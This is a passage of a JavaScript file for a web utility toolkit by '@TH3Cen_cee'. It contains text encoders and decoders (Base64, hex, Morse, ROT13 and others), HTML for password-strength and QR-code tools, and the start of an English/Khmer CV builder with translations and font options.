        const el = document.getElementById(t);
        if (el) {
            el.className = 'btn-secondary';
            el.style.background = '';
        }
    });

    const activeSection = document.getElementById(`encode-${tab}-section`);
    if (activeSection) activeSection.style.display = 'block';

    const activeTab = document.getElementById(`tab-${tab}`);
    if (activeTab) {
        activeTab.className = 'btn-primary';
        activeTab.style.background = 'linear-gradient(135deg, #667eea, #764ba2)';
    }
}

// ==================== BASE64 FUNCTIONS ====================
function encodeBase64() {
    const input = document.getElementById('base64Input').value;
    if (!input) { showError('base64Error', '⚠️ PLEASE ENTER TEXT TO ENCODE'); return; }
    try {
        const encoded = btoa(unescape(encodeURIComponent(input)));
        document.getElementById('base64Content').textContent = encoded;
        showElement('base64Result'); hideElement('base64Error');
        showToast('🔐 Encoded to Base64!');
    } catch (error) { showError('base64Error', '⚠️ ENCODING FAILED'); }
}

function decodeBase64() {
    const input = document.getElementById('base64Input').value;
    if (!input) { showError('base64Error', '⚠️ PLEASE ENTER BASE64 TEXT TO DECODE'); return; }
    try {
        const decoded = decodeURIComponent(escape(atob(input)));
        document.getElementById('base64Content').textContent = decoded;
        showElement('base64Result'); hideElement('base64Error');
        showToast('🔓 Decoded from Base64!');
    } catch (error) { showError('base64Error', '⚠️ INVALID BASE64 STRING'); }
}

// ==================== BINARY FUNCTIONS ====================
function textToBinary() {
    const text = document.getElementById('binaryTextInput').value;
    if (!text) { showError('binaryError', '⚠️ PLEASE ENTER TEXT TO CONVERT TO BINARY'); return; }
    try {
        let binaryResult = '';
        for (let i = 0; i < text.length; i++) {
            binaryResult += text.charCodeAt(i).toString(2).padStart(8, '0') + ' ';
        }
        document.getElementById('binaryContent').textContent = binaryResult.trim();
        showElement('binaryResult'); hideElement('binaryError');
        showToast('🤖 Converted to Binary!');
    } catch (error) { showError('binaryError', '⚠️ CONVERSION FAILED'); }
}

function binaryToText() {
    const binaryInput = document.getElementById('binaryInput').value.trim();
    if (!binaryInput) { showError('binaryError', '⚠️ PLEASE ENTER BINARY TO CONVERT TO TEXT'); return; }
    try {
        const binaryArray = binaryInput.split(/\s+/);
        let textResult = '';
        for (let i = 0; i < binaryArray.length; i++) {
            const cleanBinary = binaryArray[i].replace(/[^01]/g, '');
            if (cleanBinary.length === 0) continue;
            const charCode = parseInt(cleanBinary, 2);
            if (isNaN(charCode)) continue;
            textResult += String.fromCharCode(charCode);
        }
        if (textResult.length === 0) throw new Error('Invalid binary input');
        document.getElementById('binaryContent').textContent = textResult;
        showElement('binaryResult'); hideElement('binaryError');
        showToast('🔓 Decoded from Binary!');
    } catch (error) {
        showError('binaryError', '⚠️ INVALID BINARY STRING. Use space-separated 8-bit binary.');
    }
}

// ==================== ASCII FUNCTIONS ====================
function textToAscii() {
    const text = document.getElementById('asciiTextInput').value;
    if (!text) { showError('asciiError', '⚠️ PLEASE ENTER TEXT TO CONVERT TO ASCII'); return; }
    try {
        let asciiResult = '';
        for (let i = 0; i < text.length; i++) {
            asciiResult += text.charCodeAt(i) + ' ';
        }
        document.getElementById('asciiContent').textContent = asciiResult.trim();
        showElement('asciiResult'); hideElement('asciiError');
        showToast('🔤 Converted to ASCII!');
    } catch (error) { showError('asciiError', '⚠️ CONVERSION FAILED'); }
}

function asciiToText() {
    const asciiInput = document.getElementById('asciiInput').value.trim();
    if (!asciiInput) { showError('asciiError', '⚠️ PLEASE ENTER ASCII CODES'); return; }
    try {
        const asciiArray = asciiInput.split(/\s+/);
        let textResult = '';
        for (let i = 0; i < asciiArray.length; i++) {
            const code = parseInt(asciiArray[i], 10);
            if (isNaN(code) || code < 0 || code > 127) continue;
            textResult += String.fromCharCode(code);
        }
        if (textResult.length === 0) throw new Error('Invalid ASCII input');
        document.getElementById('asciiContent').textContent = textResult;
        showElement('asciiResult'); hideElement('asciiError');
        showToast('🔓 Decoded from ASCII!');
    } catch (error) {
        showError('asciiError', '⚠️ INVALID ASCII CODES. Use space-separated numbers.');
    }
}

// ==================== HEX FUNCTIONS ====================
function textToHex() {
    const text = document.getElementById('hexTextInput').value;
    if (!text) { showError('hexError', '⚠️ PLEASE ENTER TEXT TO CONVERT TO HEX'); return; }
    try {
        let hexResult = '';
        for (let i = 0; i < text.length; i++) {
            hexResult += text.charCodeAt(i).toString(16).padStart(2, '0') + ' ';
        }
        document.getElementById('hexContent').textContent = hexResult.trim().toUpperCase();
        showElement('hexResult'); hideElement('hexError');
        showToast('🔢 Converted to HEX!');
    } catch (error) { showError('hexError', '⚠️ CONVERSION FAILED'); }
}

function hexToText() {
    const hexInput = document.getElementById('hexInput').value.trim();
    if (!hexInput) { showError('hexError', '⚠️ PLEASE ENTER HEX VALUES'); return; }
    try {
        const hexArray = hexInput.split(/\s+/);
        let textResult = '';
        for (let i = 0; i < hexArray.length; i++) {
            const cleanHex = hexArray[i].replace(/[^0-9a-fA-F]/g, '');
            if (cleanHex.length === 0) continue;
            const charCode = parseInt(cleanHex, 16);
            if (isNaN(charCode)) continue;
            textResult += String.fromCharCode(charCode);
        }
        if (textResult.length === 0) throw new Error('Invalid hex input');
        document.getElementById('hexContent').textContent = textResult;
        showElement('hexResult'); hideElement('hexError');
        showToast('🔓 Decoded from HEX!');
    } catch (error) {
        showError('hexError', '⚠️ INVALID HEX VALUES. Use space-separated hex bytes.');
    }
}

// ==================== URL ENCODING FUNCTIONS ====================
function textToURL() {
    const text = document.getElementById('urlTextInput').value;
    if (!text) { showError('urlError', '⚠️ PLEASE ENTER TEXT TO URL ENCODE'); return; }
    try {
        document.getElementById('urlContent').textContent = encodeURIComponent(text);
        showElement('urlResult'); hideElement('urlError');
        showToast('🔗 URL Encoded!');
    } catch (error) { showError('urlError', '⚠️ ENCODING FAILED'); }
}

function urlToText() {
    const urlInput = document.getElementById('urlInput').value.trim();
    if (!urlInput) { showError('urlError', '⚠️ PLEASE ENTER URL ENCODED TEXT'); return; }
    try {
        document.getElementById('urlContent').textContent = decodeURIComponent(urlInput);
        showElement('urlResult'); hideElement('urlError');
        showToast('🔓 URL Decoded!');
    } catch (error) {
        showError('urlError', '⚠️ INVALID URL ENCODING. Please check your input.');
    }
}

// ==================== UNICODE FUNCTIONS ====================
function textToUnicode() {
    const text = document.getElementById('unicodeTextInput').value;
    if (!text) { showError('unicodeError', '⚠️ PLEASE ENTER TEXT TO CONVERT TO UNICODE'); return; }
    try {
        let unicodeResult = '';
        for (let i = 0; i < text.length; i++) {
            unicodeResult += '\\u' + text.charCodeAt(i).toString(16).toUpperCase().padStart(4, '0');
        }
        document.getElementById('unicodeContent').textContent = unicodeResult;
        showElement('unicodeResult'); hideElement('unicodeError');
        showToast('🌐 Converted to Unicode!');
    } catch (error) { showError('unicodeError', '⚠️ CONVERSION FAILED'); }
}

function unicodeToText() {
    const unicodeInput = document.getElementById('unicodeInput').value.trim();
    if (!unicodeInput) { showError('unicodeError', '⚠️ PLEASE ENTER UNICODE ESCAPES'); return; }
    try {
        let textResult = unicodeInput.replace(/\\u([0-9a-fA-F]{4})/g, (match, hex) => {
            return String.fromCharCode(parseInt(hex, 16));
        });
        if (textResult === unicodeInput && unicodeInput.includes('\\u')) throw new Error('No valid Unicode escapes');
        document.getElementById('unicodeContent').textContent = textResult;
        showElement('unicodeResult'); hideElement('unicodeError');
        showToast('🔓 Decoded from Unicode!');
    } catch (error) {
        showError('unicodeError', '⚠️ INVALID UNICODE. Use format \\u0048\\u0065\\u006C\\u006C\\u006F');
    }
}

// ==================== MORSE CODE FUNCTIONS ====================
const morseMap = {
    'A': '.-', 'B': '-...', 'C': '-.-.', 'D': '-..', 'E': '.',
    'F': '..-.', 'G': '--.', 'H': '....', 'I': '..', 'J': '.---',
    'K': '-.-', 'L': '.-..', 'M': '--', 'N': '-.', 'O': '---',
    'P': '.--.', 'Q': '--.-', 'R': '.-.', 'S': '...', 'T': '-',
    'U': '..-', 'V': '...-', 'W': '.--', 'X': '-..-', 'Y': '-.--',
    'Z': '--..',
    '0': '-----', '1': '.----', '2': '..---', '3': '...--', '4': '....-',
    '5': '.....', '6': '-....', '7': '--...', '8': '---..', '9': '----.',
    '.': '.-.-.-', ',': '--..--', '?': '..--..', '!': '-.-.--',
    '/': '-..-.', '(': '-.--.', ')': '-.--.-', '&': '.-...',
    ':': '---...', ';': '-.-.-.', '=': '-...-', '+': '.-.-.',
    '-': '-....-', '_': '..--.-', '"': '.-..-.', '$': '...-..-',
    '@': '.--.-.', ' ': '/'
};

const reverseMorseMap = {};
for (const [key, value] of Object.entries(morseMap)) {
    reverseMorseMap[value] = key;
}

function textToMorse() {
    const text = document.getElementById('morseTextInput').value;
    if (!text) { showError('morseError', '⚠️ PLEASE ENTER TEXT TO CONVERT TO MORSE'); return; }
    try {
        const upperText = text.toUpperCase();
        let morseResult = '';
        for (let i = 0; i < upperText.length; i++) {
            const char = upperText[i];
            if (morseMap[char]) {
                morseResult += morseMap[char] + ' ';
            } else if (char === ' ') {
                morseResult += '/ ';
            }
        }
        if (morseResult.trim().length === 0) throw new Error('No convertible characters');
        document.getElementById('morseContent').textContent = morseResult.trim();
        showElement('morseResult'); hideElement('morseError');
        showToast('📡 Converted to Morse!');
    } catch (error) {
        showError('morseError', '⚠️ CONVERSION FAILED. Some characters may not be supported.');
    }
}

function morseToText() {
    const morseInput = document.getElementById('morseInput').value.trim();
    if (!morseInput) { showError('morseError', '⚠️ PLEASE ENTER MORSE CODE'); return; }
    try {
        const morseChars = morseInput.split(/\s+/);
        let textResult = '';
        for (let i = 0; i < morseChars.length; i++) {
            const code = morseChars[i];
            if (code === '/') {
                textResult += ' ';
            } else if (reverseMorseMap[code]) {
                textResult += reverseMorseMap[code];
            }
        }
        if (textResult.length === 0) throw new Error('Invalid Morse code');
        document.getElementById('morseContent').textContent = textResult;
        showElement('morseResult'); hideElement('morseError');
        showToast('🔓 Decoded from Morse!');
    } catch (error) {
        showError('morseError', '⚠️ INVALID MORSE CODE. Use dots and dashes separated by spaces.');
    }
}

// ==================== ROT13 FUNCTIONS ====================
function rot13(str) {
    return str.replace(/[a-zA-Z]/g, function(c) {
        const base = c <= 'Z' ? 65 : 97;
        return String.fromCharCode((c.charCodeAt(0) - base + 13) % 26 + base);
    });
}

function textToRot13() {
    const text = document.getElementById('rot13TextInput').value;
    if (!text) { showError('rot13Error', '⚠️ PLEASE ENTER TEXT TO ENCODE WITH ROT13'); return; }
    try {
        document.getElementById('rot13Content').textContent = rot13(text);
        showElement('rot13Result'); hideElement('rot13Error');
        showToast('🔄 Encoded with ROT13!');
    } catch (error) { showError('rot13Error', '⚠️ ENCODING FAILED'); }
}

function rot13ToText() {
    const rot13Input = document.getElementById('rot13Input').value;
    if (!rot13Input) { showError('rot13Error', '⚠️ PLEASE ENTER ROT13 TEXT TO DECODE'); return; }
    try {
        document.getElementById('rot13Content').textContent = rot13(rot13Input);
        showElement('rot13Result'); hideElement('rot13Error');
        showToast('🔓 Decoded from ROT13!');
    } catch (error) { showError('rot13Error', '⚠️ DECODING FAILED'); }
}

// ==================== OCTAL FUNCTIONS ====================
function textToOctal() {
    const text = document.getElementById('octalTextInput').value;
    if (!text) { showError('octalError', '⚠️ PLEASE ENTER TEXT TO CONVERT TO OCTAL'); return; }
    try {
        let octalResult = '';
        for (let i = 0; i < text.length; i++) {
            octalResult += text.charCodeAt(i).toString(8).padStart(3, '0') + ' ';
        }
        document.getElementById('octalContent').textContent = octalResult.trim();
        showElement('octalResult'); hideElement('octalError');
        showToast('🔢 Converted to Octal!');
    } catch (error) { showError('octalError', '⚠️ CONVERSION FAILED'); }
}

function octalToText() {
    const octalInput = document.getElementById('octalInput').value.trim();
    if (!octalInput) { showError('octalError', '⚠️ PLEASE ENTER OCTAL VALUES'); return; }
    try {
        const octalArray = octalInput.split(/\s+/);
        let textResult = '';
        for (let i = 0; i < octalArray.length; i++) {
            const cleanOctal = octalArray[i].replace(/[^0-7]/g, '');
            if (cleanOctal.length === 0) continue;
            const charCode = parseInt(cleanOctal, 8);
            if (isNaN(charCode)) continue;
            textResult += String.fromCharCode(charCode);
        }
        if (textResult.length === 0) throw new Error('Invalid octal input');
        document.getElementById('octalContent').textContent = textResult;
        showElement('octalResult'); hideElement('octalError');
        showToast('🔓 Decoded from Octal!');
    } catch (error) {
        showError('octalError', '⚠️ INVALID OCTAL VALUES. Use space-separated octal numbers.');
    }
}

// ==================== ATBASH FUNCTIONS ====================
function atbash(str) {
    return str.replace(/[a-zA-Z]/g, function(c) {
        const base = c <= 'Z' ? 65 : 97;
        return String.fromCharCode(base + (25 - (c.charCodeAt(0) - base)));
    });
}

function textToAtbash() {
    const text = document.getElementById('atbashTextInput').value;
    if (!text) { showError('atbashError', '⚠️ PLEASE ENTER TEXT TO ENCODE WITH ATBASH'); return; }
    try {
        document.getElementById('atbashContent').textContent = atbash(text);
        showElement('atbashResult'); hideElement('atbashError');
        showToast('🔄 Encoded with Atbash!');
    } catch (error) { showError('atbashError', '⚠️ ENCODING FAILED'); }
}

function atbashToText() {
    const atbashInput = document.getElementById('atbashInput').value;
    if (!atbashInput) { showError('atbashError', '⚠️ PLEASE ENTER ATBASH TEXT TO DECODE'); return; }
    try {
        document.getElementById('atbashContent').textContent = atbash(atbashInput);
        showElement('atbashResult'); hideElement('atbashError');
        showToast('🔓 Decoded from Atbash!');
    } catch (error) { showError('atbashError', '⚠️ DECODING FAILED'); }
}

// ==================== UNIVERSAL COPY FUNCTION ====================
function copyResult(elementId) {
    const content = document.getElementById(elementId).innerText;
    if (content) copyToClipboard(content);
}

// ==================== PASSWORD TOOL ====================
function getPasswordToolHTML() {
    return `
        <div class="tool-header">
            <div class="tool-icon">🔒</div>
            <div class="tool-title">
                <h2>PASSWORD STRENGTH CHECKER</h2>
                <p>>_ Check how strong your password is</p>
            </div>
        </div>
        
        <div class="input-group">
            <label><i class="fas fa-key"></i> ENTER PASSWORD :</label>
            <input type="password" id="passwordInput" class="input-field" placeholder="Enter your password...">
            <button class="btn-secondary" style="margin-top: 8px; width: 100%;" onclick="togglePasswordVisibility()">
                <i class="fas fa-eye"></i> SHOW / HIDE PASSWORD
            </button>
        </div>
        
        <button class="btn-primary" onclick="checkPasswordStrength()">
            <i class="fas fa-shield-alt"></i> CHECK STRENGTH
        </button>
        
        <div id="passwordResult" class="result-box" style="display: none;">
            <div id="passwordInfo" class="result-content"></div>
        </div>
        
        <div id="passwordError" class="error-message" style="display: none;"></div>
        
        <div class="developer-credit">
            <i class="fas fa-crown"></i> DEVELOPED BY <span class="neon-text">@TH3Cen_cee</span>
        </div>
    `;
}

// ==================== QR CODE TOOL ====================
function getQRCodeToolHTML() {
    return `
        <div class="tool-header">
            <div class="tool-icon">📱</div>
            <div class="tool-title">
                <h2>QR CODE GENERATOR</h2>
                <p>>_ Convert text or link to QR Code</p>
            </div>
        </div>
        
        <div class="input-group">
            <label><i class="fas fa-pencil-alt"></i> ENTER TEXT OR URL :</label>
            <textarea id="qrText" class="input-field" rows="3" placeholder="Enter text, URL, or any data..."></textarea>
        </div>
        
        <button class="btn-primary" onclick="generateQRCode()">
            <i class="fas fa-qrcode"></i> GENERATE QR CODE
        </button>
        
        <div id="qrResult" class="result-box" style="display: none; text-align: center;">
            <div id="qrImageContainer"></div>
            <div style="margin-top: 15px;">
                <button class="btn-secondary" onclick="downloadQRCode()" style="width: 100%;">
                    <i class="fas fa-download"></i> DOWNLOAD PNG
                </button>
            </div>
        </div>
        
        <div id="qrError" class="error-message" style="display: none;"></div>
        
        <div class="developer-credit">
            <i class="fas fa-crown"></i> DEVELOPED BY <span class="neon-text">@TH3Cen_cee</span>
        </div>
    `;
}

// ==================== CV BUILDER TOOL (EN / KM + 36 FONTS + ULTRA-HD PDF & PNG) ====================
let currentCVLang = localStorage.getItem('cvLanguage') || 'en';
let currentCVEnFont = localStorage.getItem('cvEnFont') || 'Segoe UI';
let currentCVKmFont = localStorage.getItem('cvKmFont') || 'Kantumruy Pro';
let currentCVFontSize = localStorage.getItem('cvFontSize') || '16px';

const CV_TRANSLATIONS = {
    en: {
        builderTitle: 'CV Builder',
        hideForm: 'Hide Form',
        showForm: 'Show Form',
        downloadImg: 'Download Image (PNG)',
        savePdf: 'Save as PDF',
        secTheme: 'CV Background & Style Color',
        lblSidebarColor: 'Sidebar Background Color',
        lblPaperColor: 'Page Background Color',
        custom: 'Custom',
        secFont: 'CV Typography & Fonts',
        lblEnFont: 'English Font',
        lblKmFont: 'Khmer Font',
        lblFontSize: 'CV Text Size',
        optSizeCompact: 'Compact (Small)',
        optSizeNormal: 'Standard (Normal)',
        optSizeLarge: 'Large (Readable)',
        secProfile: 'Profile Photo & Header',
        lblPhoto: 'Upload Profile Picture',
        lblName: 'Full Name',
        phName: 'Enter your name',
        lblPosition: 'Position Applied For',
        phPosition: 'Enter position applied for',
        secContact: 'Contact Information',
        lblPhone: 'Phone Number',
        phPhone: 'Enter your phone number',
        lblEmail: 'Email Address',
        phEmail: 'Enter your email address',
        lblTelegram: 'Telegram / Secondary',
        phTelegram: 'Enter Telegram or secondary number',
        lblAddress: 'Current Address',
        phAddress: 'Enter your current address',
        secAbout: 'About Me',
        phAbout: 'Describe yourself',
        secPersonal: 'Personal Data',
        lblGender: 'Gender',
        optSelectGender: 'Select Gender',
        optMale: 'Male',
        optFemale: 'Female',
        lblNationality: 'Nationality',
        phNationality: 'Enter your nationality',
        lblDob: 'Date of Birth',
        lblMarital: 'Marital Status',
        optSelectMarital: 'Select Marital Status',
        lblHealth: 'Health',
        optSelectHealth: 'Select Health Status',
        lblPob: 'Place of Birth',
        phPob: 'Enter your Place of Birth',
        secEducation: 'Education (One per line: Year | School)',
        hintEducation: 'Format: Year | School',
        secExperience: 'Work Experience (One per line: Year | Role)',
        hintExperience: 'Format: Year | Role',
        secLanguages: 'Languages (One per line: Language | Level)',
        hintLanguages: 'Format: Language | Level',
        secComputer: 'Computer Skills (One per line)',
        phComputer: 'Enter your computer skills',
        secSkills: 'Key Skills (One per line)',
        secInterests: 'Interests (One per line)',
        cvDefaultName: 'YOUR NAME',
        cvContact: 'CONTACT',
        cvCurrentAddress: 'Current Address:',
        cvLanguages: 'LANGUAGES',
        cvComputerSkills: 'COMPUTER SKILLS',
        cvKeySkills: 'Key Skills',
        cvApplyFor: 'Apply for:',
        cvAboutMe: 'ABOUT ME',
        cvPersonalData: 'PERSONAL DATA',
        cvPdName: 'Name',
        cvPdGender: 'Gender',
        cvPdNationality: 'Nationality',
        cvPdDob: 'Date of Birth',
        cvPdPob: 'Place of Birth',
        cvPdMarital: 'Marital Status',
        cvPdHealth: 'Health',
        cvEducation: 'EDUCATION',
        cvExperience: 'WORK EXPERIENCE',
        cvInterests: 'INTERESTS'
    },
    km: {
        builderTitle: 'កម្មវិធីបង្កើត CV',
        hideForm: 'លាក់ទម្រង់បំពេញ',
        showForm: 'បង្ហាញទម្រង់បំពេញ',
        downloadImg: 'ទាញយកជារូបភាព (PNG)',
        savePdf: 'រក្សាទុកជា PDF',
        secTheme: 'ពណ៌ផ្ទៃខាងក្រោយ និងរចនាប័ទ្ម CV',
        lblSidebarColor: 'ពណ៌ផ្ទៃរបារចំហៀង',
        lblPaperColor: 'ពណ៌ផ្ទៃក្រដាស CV',
        custom: 'ផ្ទាល់ខ្លួន',
        secFont: 'ពុម្ពអក្សរ CV',
        lblEnFont: 'ពុម្ពអក្សរអង់គ្លេស',
        lblKmFont: 'ពុម្ពអក្សរខ្មែរ',
        lblFontSize: 'ទំហំអក្សរលើក្រដាស CV',
        optSizeCompact: 'តូចល្មម (Compact)',
        optSizeNormal: 'ស្តង់ដារ (Normal)',
        optSizeLarge: 'ធំច្បាស់ (Large)',
        secProfile: 'រូបថត និងចំណងជើង',
        lblPhoto: 'បញ្ចូលរូបថតផ្ទាល់ខ្លួន',
        lblName: 'ឈ្មោះពេញ',
        phName: 'បញ្ចូលឈ្មោះរបស់អ្នក',
        lblPosition: 'តំណែងដែលដាក់ពាក្យ',
        phPosition: 'បញ្ចូលតំណែងដែលដាក់ពាក្យ',
        secContact: 'ព័ត៌មានទំនាក់ទំនង',
        lblPhone: 'លេខទូរស័ព្ទ',
        phPhone: 'បញ្ចូលលេខទូរស័ព្ទ',
        lblEmail: 'អ៊ីមែល (Email)',
        phEmail: 'បញ្ចូលអាសយដ្ឋានអ៊ីមែល',
        lblTelegram: 'តេឡេក្រាម / លេខបន្ទាប់បន្សំ',
        phTelegram: 'បញ្ចូលតេឡេក្រាម ឬលេខបន្ទាប់បន្សំ',
        lblAddress: 'អាសយដ្ឋានបច្ចុប្បន្ន',
        phAddress: 'បញ្ចូលអាសយដ្ឋានបច្ចុប្បន្នរបស់អ្នក',
        secAbout: 'អំពីខ្ញុំ',
        phAbout: 'រៀបរាប់សង្ខេបអំពីខ្លួនអ្នក',
        secPersonal: 'ព័ត៌មានផ្ទាល់ខ្លួន',
        lblGender: 'ភេទ',
        optSelectGender: 'ជ្រើសរើសភេទ',
        optMale: 'ប្រុស',
        optFemale: 'ស្រី',
        lblNationality: 'សញ្ជាតិ',
        phNationality: 'បញ្ចូលសញ្ជាតិ (ឧ. ខ្មែរ)',
        lblDob: 'ថ្ងៃខែឆ្នាំកំណើត',
        lblMarital: 'ស្ថានភាពគ្រួសារ',
        optSelectMarital: 'ជ្រើសរើសស្ថានភាពគ្រួសារ',
        lblHealth: 'សុខភាព',
        optSelectHealth: 'ជ្រើសរើសស្ថានភាពសុខភាព',
        lblPob: 'ទីកន្លែងកំណើត',
        phPob: 'បញ្ចូលទីកន្លែងកំណើតរបស់អ្នក',
        secEducation: 'ការសិក្សា (មួយជួរក្នុងមួយបន្ទាត់៖ ឆ្នាំ | សាលា)',
        hintEducation: 'ទម្រង់៖ ឆ្នាំ | ឈ្មោះសាលា ឬសាកលវិទ្យាល័យ',
        secExperience: 'បទពិសោធន៍ការងារ (មួយជួរក្នុងមួយបន្ទាត់៖ ឆ្នាំ | តួនាទី)',
        hintExperience: 'ទម្រង់៖ ឆ្នាំ | តួនាទីការងារ',
        secLanguages: 'ភាសា (មួយជួរក្នុងមួយបន្ទាត់៖ ភាសា | កម្រិត)',
        hintLanguages: 'ទម្រង់៖ ភាសា | កម្រិតចេះដឹង',
        secComputer: 'ជំនាញកុំព្យូទ័រ (មួយជំនាញក្នុងមួយបន្ទាត់)',
        phComputer: 'បញ្ចូលជំនាញកុំព្យូទ័ររបស់អ្នក',
        secSkills: 'ជំនាញសំខាន់ៗ (មួយជំនាញក្នុងមួយបន្ទាត់)',
        secInterests: 'ចំណង់ចំណូលចិត្ត (មួយក្នុងមួយបន្ទាត់)',
        cvDefaultName: 'ឈ្មោះរបស់អ្នក',
        cvContact: 'ទំនាក់ទំនង',
        cvCurrentAddress: 'អាសយដ្ឋានបច្ចុប្បន្ន៖',
        cvLanguages: 'ភាសា',
        cvComputerSkills: 'ជំនាញកុំព្យូទ័រ',
        cvKeySkills: 'ជំនាញសំខាន់ៗ',
        cvApplyFor: 'ដាក់ពាក្យសម្រាប់តំណែង៖',
        cvAboutMe: 'អំពីខ្ញុំ',
        cvPersonalData: 'ព័ត៌មានផ្ទាល់ខ្លួន',
        cvPdName: 'ឈ្មោះ',
        cvPdGender: 'ភេទ',
        cvPdNationality: 'សញ្ជាតិ',
        cvPdDob: 'ថ្ងៃខែឆ្នាំកំណើត',
        cvPdPob: 'ទីកន្លែងកំណើត',
        cvPdMarital: 'ស្ថានភាពគ្រួសារ',
        cvPdHealth: 'សុខភាព',
        cvEducation: 'ការសិក្សា',
        cvExperience: 'បទពិសោធន៍ការងារ',
        cvInterests: 'ចំណង់ចំណូលចិត្ត'
    }
};

function getCVToolHTML() {
    return `
        <div class="tool-header">
            <div class="tool-icon">📄</div>
            <div class="tool-title">
                <h2>RESPONSIVE CV BUILDER</h2>
                <p>>_ Live A4 CV Editor (English / ខ្មែរ) with 36 Fonts & Ultra-HD Zoomable PDF/PNG</p>
            </div>
        </div>

        <div class="cv-builder-wrapper" id="cv-builder-wrapper">
            <div class="cv-app-shell">
                <aside class="cv-editor-panel" id="cv-editor-panel">
                    <div class="cv-editor-header">
                        <div class="cv-title-wrap">
                            <span class="cv-live-dot" title="Live Sync Active"></span>
                            <h3 id="cv-ui-title">CV Builder</h3>
                        </div>

                        <div class="cv-header-controls">
                            <button
                                type="button"
                                class="cv-lang-switch"
                                onclick="toggleCVLanguage()"
                                aria-label="Switch between English and Khmer"
                                title="Switch English / ខ្មែរ"
                            >
                                <span class="cv-lang-pill"></span>
                                <span class="cv-lang-option" data-lang="en">EN</span>
                                <span class="cv-lang-option" data-lang="km">ខ្មែរ</span>
                            </button>

                            <button
                                type="button"
                                class="cv-theme-switch"
                                onclick="toggleDarkMode()"
                                aria-label="Switch between Light Mode and Dark Mode"
                            >
                                <span class="cv-theme-pill"></span>
                                <span class="cv-theme-option" data-mode="light">☀ Light</span>
                                <span class="cv-theme-option" data-mode="dark">&lt;/&gt; Dark</span>
                            </button>

                            <button type="button" class="cv-toggle-editor-btn" id="cv-toggle-editor-btn" onclick="toggleCVEditor()">
                                Hide Form
                            </button>
                        </div>
                    </div>

                    <div class="cv-action-bar">
                        <button type="button" class="cv-btn cv-btn-img" id="cv-ui-btn-img" onclick="downloadCVAsImage()">Download Image (PNG)</button>
                        <button type="button" class="cv-btn cv-btn-pdf" id="cv-ui-btn-pdf" onclick="downloadCVAsPDF()">Save as PDF</button>
                    </div>

                    <div class="cv-editor-body">
                        <div class="cv-form-group-title" id="cv-ui-sec-font">CV Typography &amp; Fonts</div>
                        <div class="cv-form-grid-2">
                            <div class="cv-field">
                                <label for="cv-in-en-font" id="cv-ui-lbl-en-font">English Font</label>
                                <select id="cv-in-en-font">
                                    <optgroup label="Modern Sans-Serif">
                                        <option value="Segoe UI">Segoe UI (Default)</option>
                                        <option value="Inter">Inter (Clean Corporate)</option>
                                        <option value="Poppins">Poppins (Geometric Modern)</option>
                                        <option value="Montserrat">Montserrat (Bold Executive)</option>
                                        <option value="Roboto">Roboto (Classic Google)</option>
                                        <option value="Open Sans">Open Sans (Readable)</option>
                                        <option value="Lato">Lato (Warm Professional)</option>
                                        <option value="Plus Jakarta Sans">Plus Jakarta Sans (Tech)</option>
                                        <option value="Raleway">Raleway (Sleek Elegant)</option>
                                        <option value="Nunito">Nunito (Soft Rounded)</option>
                                    </optgroup>
                                    <optgroup label="Executive &amp; Academic Serif">
                                        <option value="Playfair Display">Playfair Display (Editorial)</option>
                                        <option value="Merriweather">Merriweather (Academic)</option>
                                        <option value="Lora">Lora (Refined Serif)</option>
                                        <option value="PT Serif">PT Serif (Formal Print)</option>
                                        <option value="Cinzel">Cinzel (Classic Display)</option>
                                    </optgroup>
                                    <optgroup label="Developer / Tech Monospace">
                                        <option value="Fira Code">Fira Code (Developer)</option>
                                        <option value="JetBrains Mono">JetBrains Mono (Code)</option>
                                    </optgroup>
                                </select>
                            </div>

                            <div class="cv-field">
                                <label for="cv-in-km-font" id="cv-ui-lbl-km-font">Khmer Font</label>
                                <select id="cv-in-km-font">
                                    <optgroup label="Modern Khmer Sans (អក្សរទំនើប)">
                                        <option value="Kantumruy Pro">Kantumruy Pro (កន្ទុំរុយ Pro)</option>
                                        <option value="Noto Sans Khmer">Noto Sans Khmer (ណូតូ សាន)</option>
                                        <option value="Nokora">Nokora (នគរា)</option>
                                        <option value="Kdam Thmor Pro">Kdam Thmor Pro (ក្តាមថ្ម Pro)</option>
                                        <option value="Siemreap">Siemreap (សៀមរាប)</option>
                                        <option value="Dangrek">Dangrek (ដងរែក)</option>
                                    </optgroup>
                                    <optgroup label="Formal &amp; Academic Khmer (អក្សរឯកសារផ្លូវការ)">
                                        <option value="Noto Serif Khmer">Noto Serif Khmer (ណូតូ សេរីហ្វ)</option>
                                        <option value="Battambang">Battambang (បាត់ដំបង)</option>
                                        <option value="Hanuman">Hanuman (ហនុមាន)</option>
                                        <option value="Suwannaphum">Suwannaphum (សុវណ្ណភូមិ)</option>
                                        <option value="Content">Content (អក្សរអត្ថបទ)</option>
                                        <option value="Chenla">Chenla (ចេនឡា)</option>
                                    </optgroup>
                                    <optgroup label="Traditional &amp; Heading Khmer (អក្សរមូល និងចំណងជើង)">
                                        <option value="Moul">Moul (អក្សរមូល)</option>
                                        <option value="Moulpali">Moulpali (មូលបាលី)</option>
                                        <option value="Bayon">Bayon (បាយ័ន)</option>
                                        <option value="Koulen">Koulen (គូលែន)</option>
                                        <option value="Angkor">Angkor (អង្គរ)</option>
                                        <option value="Preahvihear">Preahvihear (ព្រះវិហារ)</option>
                                        <option value="Bokor">Bokor (បូកគោ)</option>
                                        <option value="Freehand">Freehand (អក្សរដៃ)</option>
                                    </optgroup>
                                </select>
                            </div>
                        </div>

                        <div class="cv-field">
                            <label for="cv-in-font-size" id="cv-ui-lbl-font-size">CV Text Size</label>
                            <select id="cv-in-font-size">
                                <option value="14.5px" id="cv-ui-opt-size-compact">Compact (Small)</option>
                                <option value="16px" id="cv-ui-opt-size-normal" selected>Standard (Normal)</option>
                                <option value="17.5px" id="cv-ui-opt-size-large">Large (Readable)</option>
                            </select>
                        </div>

                        <div class="cv-form-group-title" id="cv-ui-sec-theme">CV Background &amp; Style Color</div>
                        <div class="cv-field">
                            <label id="cv-ui-lbl-sidebar-color">Sidebar Background Color</label>
                            <div class="cv-color-row" id="cv-sidebar-swatches">
                                <button type="button" class="cv-color-swatch active" data-color="#143d59" style="background:#143d59;" title="Classic Navy" onclick="setCVSidebarColor('#143d59')"></button>
                                <button type="button" class="cv-color-swatch" data-color="#0f766e" style="background:#0f766e;" title="Deep Teal" onclick="setCVSidebarColor('#0f766e')"></button>
                                <button type="button" class="cv-color-swatch" data-color="#065f46" style="background:#065f46;" title="Forest Green" onclick="setCVSidebarColor('#065f46')"></button>
